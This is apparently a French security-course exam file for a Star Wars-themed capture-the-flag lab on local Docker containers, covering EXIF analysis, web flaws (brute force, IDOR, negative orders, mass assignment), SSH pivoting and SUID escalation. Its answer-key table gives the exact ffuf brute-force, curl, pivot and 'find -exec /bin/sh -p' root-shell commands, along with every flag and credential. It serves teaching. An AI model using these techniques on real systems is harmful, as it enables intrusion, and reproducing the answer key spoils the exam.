# Dossier d'Examen Pratique — Opération HoloNet (Thème Star Wars)
* **Auteurs :** Ethan Scherlippens, Léo Lelievre
* **Environnement :** Kali Linux  
* * **Notions couvertes :** TP1 (OSINT / Métadonnées), TP2 (Reconnaissance active), TP5 (Sécurité Web / OWASP Top 10), TP6 (Pivot réseau & Escalade de privilèges SUID)


## Partie 1 : Prérequis & Règles de pare-feu  

### 1. Inventaire de la VM et des conteneurs Docker
* **Images Docker de base utilisées :**
  * `python:3.11-slim` : conteneur applicatif web `sw-imperial-web` (`flask`)
  * `ubuntu:22.04` : conteneurs `sw-rebel-terminal`, `sw-communications` et `sw-deathstar-core` (`openssh-server`, `openssh-client`, `nmap`, `iputils-ping`, `curl`)
* **Outils et fichiers requis sur la VM Kali hôte :**
  * Paquets système : `docker.io`, `docker-compose`, `libimage-exiftool-perl` (`exiftool`), `ffuf`, `burpsuite`, `curl`
  * fichier de mot de passes décompressée : `/usr/share/wordlists/rockyou.txt` (`sudo gunzip -k /usr/share/wordlists/rockyou.txt.gz`)
* **Démarrage de l'infrastructure :**
  ```bash
  cd ~/examStarWars
  docker compose up -d --build
  ```

### 2. Sites web autorisés à traverser le pare-feu
- **Pendant l'examen : AUCUN site web externe nécessaire**. L'intégralité de l'épreuve tourne en local via Docker sur `http://127.0.0.1:8080`.
- *(Note pour la préparation préalable de la VM uniquement : si les images Docker ne sont pas encore compilées sur la VM, autoriser temporairement `registry-1.docker.io`, `deb.debian.org` et `archive.ubuntu.com` le temps d'exécuter `docker compose build`.)*

## Partie 2 : Énoncé de l'Examen 

### Contexte de la mission
L'Alliance Rebelle a intercepté l'accès local au **Portail Logistique HoloNet** de l'Empire Galactique (`http://127.0.0.1:8080`). Votre objectif est de compromettre l'infrastructure impériale de bout en bout, de récupérer les **5 flags principaux** (ainsi que le flag bonus).

**Format des flags :** `FLAGx{...}`

### Mission 1 : Analyse OSINT & Métadonnées (TP1)
1. Explorez le portail impérial sur `http://127.0.0.1:8080` et téléchargez l'archive publique `etoileNoire.jpeg`.
2. Analysez les métadonnées du fichier afin d'extraire le **`FLAG1`** ainsi que l'adresse IP d'un relais interne exposé sur la DMZ.

### Mission 2 : Audit Applicatif & API Web (TP5)
1. **Authentification faible (`FLAG2`) :** Repérez l'adresse e-mail d'un haut dignitaire impérial mentionnée sur le portail. Effectuez une attaque par dictionnaire sur l'endpoint d'authentification (`POST /api/login`) à l'aide de `rockyou.txt` pour retrouver son mot de passe et extraire le **`FLAG2`** ainsi que des identifiants SSH internes.(utilisez ffuf)  
2. **Contrôle d'accès défaillant (`FLAG3` — IDOR) :** Créez un compte recrue sur le portail (`POST /api/register`), consultez votre propre manifeste de cargaison (`GET /api/cargo/<id>`), puis exploitez une vulnérabilité IDOR en conservant votre session active pour lire le manifeste privé du haut dignitaire (`id=2`) et récupérer le **`FLAG3`**.
3. **Logique métier (`FLAG4`) :** Contournez la restriction côté client du formulaire de commande (`POST /api/order`) afin de générer un total de crédits négatif et obtenir le **`FLAG4`**.
4. **Bonus (`FLAG_BONUS` — Mass Assignment) :** Lors de l'inscription via l'API (`POST /api/register`), injectez un paramètre supplémentaire dans le JSON pour obtenir directement le rôle `sith_lord`.

### Mission 3 : Reconnaissance Réseau, Pivot & Escalade `root` (TP2 & TP6)
Pour cette phase, connectez-vous à votre terminal rebelle isolé sur le réseau DMZ :
```bash
docker exec -it sw-rebel-terminal bash
```
1. **Vérification d'isolation & Reconnaissance :** Vérifiez que le cœur de l'Étoile Noire (`172.24.0.3`) n'est pas joignable directement depuis `sw-rebel-terminal`. Scannez ensuite le relais découvert à la Mission 1 (`172.23.0.10`) avec `nmap` pour identifier son service actif et ses identifiants de maintenance.
2. **Pivot réseau :** Utilisez `172.23.0.10` comme rebond pour accéder en SSH au serveur interne `172.24.0.3` à l'aide des identifiants récupérés lors de la Mission 2.
3. **Escalade de privilèges (`FLAG5`) :** Une fois connecté sur `sw-deathstar-core`, recherchez un binaire système mal configuré possédant le bit **SUID**, élevez vos privilèges en `root` et lisez le fichier `/root/flag_final.txt` contenant le **`FLAG5`**.

## Partie 3 : Corrigé

| Étape / Critère | Commande / Exploitation attendue | Résultat / Flag attendu |
| :--- | :--- | :--- |
| **M1 — Métadonnées EXIF** | `exiftool etoileNoire.jpeg` | `FLAG1{D34TH_5T4R_PL4N5}` + IP `172.23.0.10` |
| **M2.1 — Brute-force Login** | `ffuf -w /usr/share/wordlists/rockyou.txt -X POST -u http://127.0.0.1:8080/api/login -H 'Content-Type: application/json' -d '{"email":"vader@empire.gov","password":"FUZZ"}' -mc 200` (mot de passe : `skywalker`) | `FLAG2{BRUT3F0RC3_TH3_F0RC3}` + SSH `moff / t4rk1n!` |
| **M2.2 — IDOR Cargo** | `curl -s "http://127.0.0.1:8080/api/cargo/2?user_id=3"` (ou via Burp Repeater) | `FLAG3{IDOR_D4RTH_C4RG0}` |  
| **M2.3 — Logique métier** | `curl -s -X POST http://127.0.0.1:8080/api/order -H 'Content-Type: application/json' -d '{"item":"blaster","qty":-10,"unit_price":500}'` | `FLAG4{N3G4T1V3_CR3D1TS_H4CK}` (`total_credits: -5000`) |
| **M3.1 — Recon & Isolation** | `ping -c 1 172.24.0.3` (échec) + `nmap -sV -p 22 172.23.0.10` | Bannière SSH révélant `relay / hoth2026` |
| **M3.2 — Pivot réseau** | `ssh -t relay@172.23.0.10 "ssh moff@172.24.0.3"` (ou tunnel SOCKS `-D`) | Shell ouvert sur `172.24.0.3` en tant que `moff` |
| **M3.3 — Escalade SUID** | `find / -perm -4000 2>/dev/null` puis `find . -exec /bin/sh -p \; -quit` et `cat /root/flag_final.txt` | `FLAG5{D34TH_ST4R_R00T_D3STR0Y3D}` |
| **Bonus — Mass Assignment** | `POST /api/register` avec `{"email":"...","password":"...","role":"sith_lord"}` | `FLAG_BONUS{M4SS_4SS1GNM3NT_S1TH}` |
